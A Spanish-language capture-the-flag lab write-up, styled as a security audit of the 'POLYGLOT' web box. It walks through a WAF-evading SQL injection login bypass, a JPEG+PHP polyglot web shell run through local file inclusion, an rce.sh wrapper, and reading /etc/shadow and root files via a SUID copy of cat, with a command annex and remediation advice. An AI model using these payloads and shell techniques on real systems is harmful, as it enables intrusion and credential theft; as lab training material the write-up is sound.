# Auditoría de Seguridad — POLYGLOT

**Objetivo:** `172.17.0.2` (contenedor POLYGLOT · Whoami-Labs)  
**Fecha de evaluación:** 17 de diciembre de 2026  
**Autor:** chifay  
**Modalidad:** Auditoría blackbox de aplicación web y escalada de privilegios  
**Dificultad:** Insane  
**MITRE ATT&CK:** T1190 · T1027 · T1505.003 · T1548.001 · T1552.001  
**NIST:** SP-DEV-002 (Software Security Assessor)  
**Resultado:** Compromiso total del laboratorio — obtención de `user.txt` y `root.txt`

---

## 1. Resumen ejecutivo

Se realizó una auditoría de seguridad blackbox contra el host `172.17.0.2`, que expone un portal web corporativo denominado **Nexus Tech** sobre Apache/PHP. El análisis identificó una cadena de explotación completa que permite pasar de un usuario no autenticado a la lectura de archivos con privilegios de `root`:

1. **Bypass de autenticación (SQL Injection + evasión de WAF):** el formulario de login concatena los parámetros en una consulta SQLite y utiliza un WAF basado en lista negra. Mediante comentarios SQL como separador de espacios y el operador `IS` se consigue iniciar sesión como `nexus_admin` sin credenciales válidas.
2. **Carga de archivo políglota + LFI → RCE:** el panel autenticado permite subir imágenes. La validación combina una lista negra incompleta de extensiones con `getimagesize()`. Se construyó un archivo que es simultáneamente un JPEG válido y código PHP; el parámetro `page` de `panel.php` lo incluye mediante `include()`, ejecutando código como `www-data`.
3. **Escalada de privilegios:** se descubrió el binario SUID `root` `/usr/bin/sys-reader`. El análisis del binario demostró que es una copia byte a byte de `/bin/cat` con el bit SUID activado, lo que permite leer cualquier archivo como `root`, incluido `/root/root.txt`.

### Flags obtenidas

| Flag | Ruta en el objetivo | Valor |
|---|---|---|
| Usuario | `/var/www/html/user.txt` | `Polyglot{REDACTED}` |
| Root | `/root/root.txt` | `Polyglot{REDACTED}` |

### Cadena de ataque

```
Reconocimiento (21/22/80)
        │
        ▼
SQLi en login.php + bypass de WAF  ──►  sesión nexus_admin
        │
        ▼
Upload de JPEG+PHP políglota (.jpg)  ──►  LFI en panel.php?page=uploads/…
        │
        ▼
RCE como www-data  ──►  /var/www/html/user.txt (flag usuario)
        │
        ▼
Enumeración SUID  ──►  /usr/bin/sys-reader = /bin/cat SUID root
        │
        ▼
Lectura de /etc/shadow y /root/root.txt como root (flag root)
```

**Valoración global:** Crítica. La cadena permite comprometer completamente el servidor web y acceder a información reservada de `root`.

---

## 2. Alcance y metodología

- **Alcance:** `172.17.0.2`, servicios TCP `21`, `22` y `80`.
- **Enfoque:** caja negra, sin credenciales ni información previa del sistema.
- **Herramientas:** `nmap`, `curl`, `python3`, `file`, `xxd`, `php`, `strings`, `objdump`, `readelf`, `md5sum`, `sha256sum`, `cmp` y la terminal de Kali Linux.
- **Método:** enumeración de servicios y endpoints → análisis manual del comportamiento del login y del WAF → pruebas controladas de subida → explotación de LFI/RCE → enumeración y análisis del binario SUID.
- Las capturas de la terminal Kali incluidas en este informe constituyen la evidencia visual de cada fase.

---

## 3. Reconocimiento

La primera fase consistió en el descubrimiento de puertos, servicios y superficies web expuestas.

![Figura 1. Reconocimiento de red y web](evidence/01_recon.png)

*Figura 1. Escaneo de servicios con Nmap, identificación del portal y comprobación de endpoints y FTP anónimo.*

### 3.1 Servicios expuestos

| Puerto | Estado | Servicio | Versión |
|---|---|---|---|
| 21/tcp | Abierto | FTP | vsftpd 3.0.3 |
| 22/tcp | Abierto | SSH | OpenSSH 8.4p1 Debian 5+deb11u7 |
| 80/tcp | Abierto | HTTP | Apache httpd 2.4.67 (Debian) |

El acceso FTP anónimo fue rechazado con `530 Access denied`. El vector principal es, por tanto, la aplicación web publicada en el puerto 80.

### 3.2 Enumeración web

- Página principal: **Nexus Tech | Cybersecurity Consulting**.
- Endpoints públicos: `index.php`, `about.php`, `services.php`, `login.php`.
- Endpoints protegidos: `panel.php` y `upload.php` redirigen (`302`) a `login.php` sin sesión.
- El pie de página de la web muestra el correo `nexus_admin@nexustech.local`, que revela el nombre de la cuenta administradora.
- Cabeceras observadas: `Server: Apache/2.4.67 (Debian)`; la cookie de sesión `PHPSESSID` se emite sin `HttpOnly`, `Secure` ni `SameSite`.

---

## 4. Fase 1 — Bypass de autenticación: SQL Injection + evasión de WAF

El formulario de `login.php` envía `username` y `password` por `POST`. Al enviar credenciales comunes se comprueba que existe un WAF que inspecciona ambos parámetros y bloquea ciertas cadenas.

![Figura 2. Bypass del WAF y login como nexus_admin](evidence/02_sqli_waf_bypass.png)

*Figura 2. Bloqueo del WAF ante `admin`, error SQL con una comilla y bypass exitoso con `'/**/IS/**/0--`, obteniendo acceso al panel como `nexus_admin`.*

### 4.1 Caracterización blackbox del filtro

Se realizaron pruebas manuales variando mayúsculas/minúsculas, espacios y operadores. Los resultados más relevantes:

| Entrada de prueba (`username`) | Respuesta observada | Deducción |
|---|---|---|
| `admin`, `Admin`, `ADMIN` | `[WAF] ACCESS DENIED` | Filtro insensible a mayúsculas que busca la subcadena `admin` |
| `admi`, `adm` | `Invalid credentials` | No bloquea prefijos; el filtro no es por coincidencia exacta |
| `'` | HTTP 500 | La comilla rompe la consulta SQL → concatenación directa |
| `'--` | `Invalid credentials` (sin 500) | `--` funciona como comentario SQL |
| `'#` | HTTP 500 | `#` no es comentario → descarta MySQL; compatible con SQLite |
| `' OR 1=1-- -` | `[WAF] ACCESS DENIED` | Bloquea espacios y/o la palabra `OR` |
| `' || 1#` | `[WAF] ACCESS DENIED` | El espacio es suficiente para activar el WAF |
| `'||'x'--` | `Invalid credentials` | `||` se interpreta como concatenación de cadenas (SQLite), no como OR lógico |
| `'||1#` | HTTP 500 | Sin espacios atraviesa el WAF; `#` sigue siendo inválido para el motor |

A partir del comportamiento se dedujo una lista negra de subcadenas, sensible a mayúsculas y minúsculas, que incluye al menos: **espacio**, `=`, `OR`, `AND`, `UNION`, `admin`, `SELECT`. La revisión post-explotación de `login.php` confirmó exactamente esa lista y el uso de `stripos()`:

```php
$blacklist = [' ', '=', 'OR', 'AND', 'UNION', 'admin', 'SELECT'];
$query = "SELECT * FROM users WHERE username='$username' AND password='$password'";
$result = $db->query($query);
```

El motor es SQLite (`new SQLite3('/var/lib/nexus/db.sqlite')`), lo que explica que `#` no funcione como comentario y que `||` sea concatenación.

### 4.2 Construcción del bypass

Para esquivar la lista negra se aplicaron las siguientes sustituciones:

| Restricción | Alternativa utilizada |
|---|---|
| Espacio bloqueado | Comentario en línea `/**/`, que SQLite trata como espacio en blanco |
| `=` bloqueado | Operador `IS` |
| `OR` / `AND` bloqueados | Expresión booleana sin conectores lógicos: `(username='') IS 0` |
| `admin` bloqueado | No es necesario nombrar al usuario: se devuelve la primera fila |
| `-- ` con espacio final | SQLite acepta `--` como comentario hasta el final de la línea sin espacio posterior |

El payload final enviado es:

```http
POST /login.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username='/**/IS/**/0--&password=test
```

La consulta resultante en el servidor es:

```sql
SELECT * FROM users WHERE username=''/**/IS/**/0--' AND password='test'
```

`/**/` actúa como separador y `--` comenta el resto de la consulta (la comilla de cierre y la comprobación de contraseña). La expresión evaluada es `(username='') IS 0`: para cualquier usuario con nombre no vacío, `username=''` devuelve `0`, y `0 IS 0` es verdadero. SQLite devuelve la primera fila de `users` (`nexus_admin`) y la aplicación crea la sesión.

Resultado:

- Respuesta `HTTP/1.1 302 Found` con `Location: panel.php`.
- Cookie `PHPSESSID` válida guardada en `cookies.txt`.
- El panel muestra `Welcome, nexus_admin` y el formulario de subida de archivos.

**Impacto:** bypass completo de autenticación y acceso al panel administrativo sin conocer credenciales. La naturaleza de lista negra del WAF y la concatenación de SQL son la causa raíz.

---

## 5. Fase 2 — Archivo políglota, LFI y ejecución remota de comandos

El panel autenticado ofrece la subida de una «imagen de diagnóstico» (JPEG/PNG) mediante el campo `avatarFile` a `upload.php`.

![Figura 3. Validación y subida del políglota JPEG+PHP](evidence/03_upload_polyglot.png)

*Figura 3. El archivo `polyglot_shell.jpg` es un JPEG 32×32 válido, supera `getimagesize()` y contiene código PHP embebido. Un archivo PHP puro es rechazado, mientras que el políglota se sube correctamente.*

### 5.1 Análisis de la validación de subida

Las pruebas de subida permitieron caracterizar el filtro:

| Archivo subido | Extensión | Resultado |
|---|---|---|
| PHP puro (`<?php echo ... ?>`) | `.php` | Rechazado (`panel.php?error=invalid_file`) |
| PHP puro | `.png` | Rechazado (contenido no es imagen) |
| Solo cabecera PNG (8 bytes) | `.png` | Rechazado |
| Cabecera PNG + PHP | `.png` | Aceptado (pasa `getimagesize()`) |
| JPEG válido + PHP embebido | `.phtml` | Aceptado y ejecutado directamente |
| JPEG válido + PHP embebido | `.jpg` | Aceptado |
| JPEG válido + PHP embebido | `.phar` | Aceptado y ejecutado directamente |
| JPEG válido + PHP embebido | `.pht`, `.php7`, `.inc` | Aceptado, sin ejecución directa |

La validación efectiva consiste en:

1. **Lista negra de extensiones** (no lista blanca): se rechazan algunas extensiones peligrosas, pero no `phtml` ni `phar`.
2. **Comprobación de contenido con `getimagesize()`**: el archivo debe ser reconocido como imagen; el código PHP añadido al final de un JPEG/PNG válido no invalida esa comprobación.

La revisión post-explotación de `upload.php` confirmó el código:

```php
$fileExt = strtolower(pathinfo($fileName, PATHINFO_EXTENSION));
$blacklisted_exts = ['php', 'php3', 'php4', 'exe', 'sh'];
if (in_array($fileExt, $blacklisted_exts)) { /* rechazo */ }

$imageInfo = @getimagesize($_FILES['avatarFile']['tmp_name']);
if ($imageInfo === false) { /* rechazo */ }

move_uploaded_file($_FILES['avatarFile']['tmp_name'], 'uploads/' . $fileName);
```

### 5.2 Construcción y subida del políglota

Se partió de una imagen JPEG legítima de 32×32 píxeles y se añadió al final un bloque PHP:

```php
<?php echo "\n<<<START>>>\n"; if(isset($_GET["c"])){system($_GET["c"]);} echo "\n<<<END>>>\n"; ?>
```

El archivo resultante, `polyglot_shell.jpg` (397 bytes), es válido para ambos intérpretes:

- Herramienta `file`: `JPEG image data, JFIF standard 1.01, ... precision 8, 32x32, components 3`.
- `getimagesize()` en PHP: `32x32 · image/jpeg`.
- El volcado hexadecimal muestra el código PHP al final del archivo.
- La extensión `.jpg` no está en la lista negra y supera la comprobación de imagen.

La subida devuelve:

```http
HTTP/1.1 302 Found
Location: index.php?page=uploads%2Fpolyglot_shell.jpg
```

La redirección evidencia el parámetro `page` con la ruta del archivo subido.

### 5.3 Descubrimiento del LFI y ejecución

El parámetro `page` no tiene efecto en `index.php`, pero sí en `panel.php`, que lo pasa directamente a `include()`:

```php
$page = isset($_GET['page']) ? $_GET['page'] : '';
if ($page) {
    include($page);
    exit;
}
```

Pruebas blackbox realizadas sobre el panel autenticado:

```bash
# Lectura de archivo local del sistema
curl -s -b cookies.txt 'http://172.17.0.2/panel.php?page=/etc/passwd' | head -2
# root:x:0:0:root:/root:/bin/bash
# daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
```

Al incluir el políglota subido, PHP envía al cliente los bytes de la imagen y ejecuta el bloque `<?php ... ?>` incrustado:

```bash
curl -s -b cookies.txt \
  'http://172.17.0.2/panel.php?page=uploads/polyglot_shell.jpg&c=id' | strings | tail -4
```

Resultado:

```text
JFIF
<<<START>>>
uid=33(www-data) gid=33(www-data) groups=33(www-data)
<<<END>>>
```

Se obtiene así ejecución remota de comandos como el usuario del servidor web `www-data`. Para facilitar las pruebas se creó el envoltorio `rce.sh`, que extrae únicamente la salida entre los marcadores `<<<START>>>` y `<<<END>>>`.

![Figura 4. LFI en panel.php, RCE y flag de usuario](evidence/04_rce_user_flag.png)

*Figura 4. Confirmación del LFI (`/etc/passwd`), ejecución de `id` como `www-data` y lectura de `/var/www/html/user.txt`.*

La flag de usuario se encuentra en `/var/www/html/user.txt`, propiedad de `www-data` y con permisos `-r--------`:

```bash
./rce.sh 'ls -la /var/www/html/user.txt; cat /var/www/html/user.txt'
# -r-------- 1 www-data www-data 33 Dec 17 17:34 /var/www/html/user.txt
# Polyglot{REDACTED}
```

### 5.4 Vía alternativa de ejecución: `.phtml` / `.phar`

Además del LFI, se comprobó que un archivo con extensión `.phtml` o `.phar` se ejecuta directamente en `/uploads/…`, ya que Apache tiene habilitado `mod_php` con:

```apache
<FilesMatch ".+\.ph(ar|p|tml)$">
    SetHandler application/x-httpd-php
</FilesMatch>
```

El archivo `uploads/.htaccess` intenta desactivar el motor PHP y forzar `text/plain` para `.phtml`, entre otras extensiones:

```apache
php_flag engine off
AddType text/plain .php .phtml .php3 .php4 .php5 .php7 .pht
Options -Indexes
```

Sin embargo, la configuración de Apache establece `AllowOverride None` para `/var/www/`, por lo que ese `.htaccess` no se aplica. Como consecuencia:

- `.phtml` y `.phar` están fuera de la lista negra de `upload.php` y se ejecutan directamente.
- El listado de directorio de `/uploads/` está habilitado (la directiva `Options -Indexes` del `.htaccess` tampoco se aplica), exponiendo los nombres de los archivos subidos.

La vía principal documentada en este informe es el políglota `.jpg` incluido mediante LFI, que no depende de estas malas configuraciones y demuestra el concepto completo de «polyglot».

**Impacto:** ejecución remota de comandos como `www-data` y lectura de la flag de usuario. La combinación de validación insuficiente de archivos y un `include()` controlable por el usuario conduce a compromiso total de la aplicación.

---

## 6. Fase 3 — Escalada de privilegios: binario SUID `sys-reader`

Con acceso como `www-data`, se enumeraron los binarios con bit SUID.

![Figura 5. Enumeración de binarios SUID](evidence/05_privesc_suid_enum.png)

*Figura 5. Enumeración de archivos SUID. Destaca `/usr/bin/sys-reader`, propiedad de `root` y con bit SUID activo.*

Entre los binarios SUID estándar del sistema aparece un ejecutable no habitual:

```text
-rwsr-xr-x 1 root root 43936 Dec 17 17:34 /usr/bin/sys-reader
```

### 6.1 Análisis del binario

Se descargó el binario a la máquina auditora (codificado en base64 a través del RCE) y se analizó localmente:

| Propiedad | Valor |
|---|---|
| Tipo | ELF 64-bit LSB pie executable, x86-64, stripped |
| Tamaño | 43 936 bytes |
| BuildID | `e6afa43e1e280bd06c018f541c7ae46a2ebda83c` |
| SHA-256 | `e9165e34728e37ee65bf80a2f64cd922adeba2c9f5bef88132e1fc3fd891712b` |
| MD5 en el objetivo (`/usr/bin/sys-reader`) | `d1c38b077c93bf89dd2ef78f4e8c9cd6` |
| MD5 en el objetivo (`/bin/cat`) | `d1c38b077c93bf89dd2ef78f4e8c9cd6` |
| Resultado de `cmp` | **Idénticos** |

El análisis estático mostró que el binario se comporta como la utilidad GNU `cat`:

- `sys-reader --version` → `cat (GNU coreutils) 8.32`.
- El texto de ayuda corresponde exactamente a `cat` («Concatenate FILE(s) to standard output»).
- `strings` no revela funcionalidades adicionales ni backdoors; las cadenas apuntan al binario estándar de coreutils.
- Las importaciones dinámicas son las propias de `cat` (`open`, `read`, `write`, `fwrite`, etc.); no aparecen `system`, `popen`, `execve` ni llamadas de gestión de privilegios.

La comparación directa en el host confirma que `/usr/bin/sys-reader` es una copia byte a byte de `/bin/cat`, pero con el bit SUID de `root` activado. El «binario personalizado» es, por tanto, un `cat` con privilegios efectivos de `root`.

![Figura 6. Confirmación de `sys-reader` como `cat` SUID root y lectura de la flag root](evidence/06_privesc_root_flag.png)

*Figura 6. Hashes idénticos con `/bin/cat`, versión GNU coreutils, lectura de `/etc/shadow` y lectura de `/root/root.txt` pese a que el directorio `/root` no es accesible para `www-data`.*

### 6.2 Explotación

Cualquier archivo legible por `root` puede leerse a través de `sys-reader`:

```bash
# Archivo accesible solo por root
./rce.sh '/usr/bin/sys-reader /etc/shadow | head -2'
# root:*:20591:0:99999:7:::
# daemon:*:20591:0:99999:7:::

# El directorio /root no es accesible para www-data...
./rce.sh 'ls /root 2>&1; /usr/bin/sys-reader /root/root.txt'
# ls: cannot open directory '/root': Permission denied
# Polyglot{REDACTED}
```

La flag de `root` se obtiene directamente de `/root/root.txt`:

```text
Polyglot{REDACTED}
```

**Impacto:** lectura arbitraria de archivos con UID efectivo 0. Aunque el binario no permite escribir ni abrir una shell directamente, la fuga de información privilegiada (flag de root, hashes de contraseñas en `/etc/shadow`) supone el compromiso del objetivo máximo del laboratorio.

---

## 7. Hallazgos adicionales

Durante la fase post-explotación se identificaron otros problemas de seguridad:

| ID | Hallazgo | Severidad | Detalle |
|---|---|---|---|
| H-04 | Credenciales en texto plano en base de datos | Alta | `/var/lib/nexus/db.sqlite` (permisos `644`, propiedad `www-data`) contiene la tabla `users` con `nexus_admin` y la contraseña `[REDACTADO]` en claro. |
| H-05 | Configuración insegura de Apache/uploads | Media | `AllowOverride None` invalida `uploads/.htaccess`; listado de directorios activo en `/uploads/`; extensión `.phtml`/`.phar` ejecutable; directorio `uploads/` con permisos `0777`. |
| H-06 | Software obsoleto y hardening insuficiente | Media | PHP 7.4.33 (fin de soporte en noviembre de 2022), Apache 2.4.67, OpenSSH 8.4p1; cookie `PHPSESSID` sin `HttpOnly`/`Secure`/`SameSite`; servicio sobre HTTP sin TLS; ausencia de cabeceras de seguridad (CSP, X-Frame-Options, HSTS). |
| H-07 | Fuga de información en la web pública | Baja | El pie de página de `index.php` expone el correo `nexus_admin@nexustech.local`, facilitando la enumeración de cuentas. |

---

## 8. Matriz de riesgos y recomendaciones

| ID | Hallazgo | Severidad | Recomendaciones |
|---|---|---|---|
| H-01 | SQL Injection en login con bypass de WAF (lista negra evadible) | **Crítica** | Sustituir la concatenación por consultas preparadas con parámetros enlazados. Eliminar la dependencia del WAF como control principal. Aplicar validación de entrada por lista blanca, límites de intentos y autenticación multifactor. |
| H-02 | Subida de archivo políglota + LFI en `panel.php` → RCE | **Crítica** | Validar la extensión mediante lista blanca y verificar el MIME real; re-codificar las imágenes en el servidor y renombrarlas aleatoriamente; almacenar las subidas fuera del `DocumentRoot`. En `panel.php`, sustituir `include($_GET['page'])` por una lista blanca de plantillas. Deshabilitar la ejecución de PHP en `uploads/` mediante configuración del virtual host (`php_admin_flag engine off` / `SetHandler none`) y no depender de `.htaccess` (`AllowOverride`). Desactivar el listado de directorios. |
| H-03 | Binario SUID `root` `/usr/bin/sys-reader` (copia de `cat`) | **Alta** | Eliminar el bit SUID o retirar el binario. Si se requiere lectura privilegiada, usar `sudo` con reglas mínimas y registro de auditoría. Revisar periódicamente los archivos SUID del sistema. |
| H-04 | Contraseña en texto plano en SQLite | **Alta** | Almacenar únicamente hashes robustos (`password_hash` con Argon2id o bcrypt) y aplicar `password_verify`. Restringir permisos del archivo de base de datos y evitar credenciales reutilizables. |
| H-05 | `.htaccess` ineficaz, listado de directorios y permisos `0777` | **Media** | Aplicar las restricciones en la configuración de Apache; usar `0770` o `0755` según necesidad; deshabilitar `Indexes`; revisar extensiones ejecutables por `mod_php`. |
| H-06 | PHP 7.4 EOL, cookies sin flags, HTTP sin cifrar | **Media** | Actualizar a una versión soportada de PHP y del stack web. Configurar cookies con `HttpOnly`, `Secure` y `SameSite`; forzar HTTPS; añadir cabeceras de seguridad y revisar la configuración de PHP (`display_errors`, `expose_php`). |
| H-07 | Correo administrativo expuesto en la web | **Baja** | Evitar mostrar datos de cuentas internas en páginas públicas. |

---

## 9. Conclusión

POLYGLOT presenta una cadena de vulnerabilidades encadenables que lleva desde un atacante no autenticado hasta la lectura de archivos con privilegios de `root`. El punto de entrada es una inyección SQL protegida por un WAF de lista negra fácilmente evadible; el acceso al panel permite subir un archivo políglota que, combinado con una inclusión local de archivos, proporciona ejecución remota de comandos; y la presencia de un binario SUID que es una copia de `cat` permite leer la flag de `root`.

Desde la perspectiva de mitigación, la prioridad debe ser eliminar la concatenación SQL y el `include()` controlable por el usuario, sustituir las validaciones basadas en listas negras por listas blancas y re-codificación de imágenes, y retirar privilegios SUID innecesarios. Las medidas de hardening adicionales (cookies seguras, HTTPS, actualización de PHP y gestión adecuada de credenciales) reducen la superficie de ataque y el impacto de futuros fallos.

### Evidencias y artefactos

| Evidencia | Descripción |
|---|---|
| `evidence/01_recon.png` | Reconocimiento de red y web |
| `evidence/02_sqli_waf_bypass.png` | Bypass del WAF y login como `nexus_admin` |
| `evidence/03_upload_polyglot.png` | Validación y subida del políglota JPEG+PHP |
| `evidence/04_rce_user_flag.png` | LFI, RCE como `www-data` y flag de usuario |
| `evidence/05_privesc_suid_enum.png` | Enumeración de binarios SUID |
| `evidence/06_privesc_root_flag.png` | Análisis de `sys-reader` y flag de root |
| `polyglot_shell.jpg` | Archivo políglota utilizado en la explotación |
| `rce.sh` | Envoltorio de ejecución remota vía LFI |

> Los artefactos sensibles (flags, base de datos y binario SUID) no se publican en este repositorio.

---

## Anexo A — Reproducción de comandos clave

### A.1 Bypass del login

```bash
curl -s -D - -c cookies.txt \
  -d "username='/**/IS/**/0--" \
  -d 'password=test' \
  http://172.17.0.2/login.php | grep -Ei '^HTTP|^Location'
# HTTP/1.1 302 Found
# Location: panel.php
```

### A.2 Creación del políglota

```bash
# test.jpg: imagen JPEG válida de 32x32
{
  cat test.jpg
  printf '%s' '<?php echo "\n<<<START>>>\n"; if(isset($_GET["c"])){system($_GET["c"]);} echo "\n<<<END>>>\n"; ?>'
} > polyglot_shell.jpg

file polyglot_shell.jpg
# JPEG image data, JFIF standard 1.01, ... 32x32, components 3

php -r '$i=getimagesize("polyglot_shell.jpg"); printf("%dx%d %s\n", $i[0], $i[1], $i["mime"]);'
# 32x32 image/jpeg
```

### A.3 Subida y ejecución

```bash
curl -s -D - -o /dev/null -b cookies.txt \
  -F 'avatarFile=@polyglot_shell.jpg' \
  http://172.17.0.2/upload.php | grep -E '^HTTP|^Location'
# HTTP/1.1 302 Found
# Location: index.php?page=uploads%2Fpolyglot_shell.jpg
```

Contenido de `rce.sh`:

```bash
#!/bin/bash
curl -sS -b cookies.txt --get \
  --data-urlencode "page=uploads/polyglot_shell.jpg" \
  --data-urlencode "c=$*" \
  "http://172.17.0.2/panel.php" |
  sed -n '/<<<START>>>/,/<<<END>>>/p' | sed '1d;$d'
```

### A.4 Escalada de privilegios

```bash
./rce.sh 'find / -perm -4000 -type f 2>/dev/null'
# ... /usr/bin/sys-reader ...

./rce.sh 'md5sum /bin/cat /usr/bin/sys-reader; cmp /bin/cat /usr/bin/sys-reader && echo IDENTICOS'
# d1c38b077c93bf89dd2ef78f4e8c9cd6  /bin/cat
# d1c38b077c93bf89dd2ef78f4e8c9cd6  /usr/bin/sys-reader
# IDENTICOS

./rce.sh '/usr/bin/sys-reader /root/root.txt'
# Polyglot{REDACTED}
```
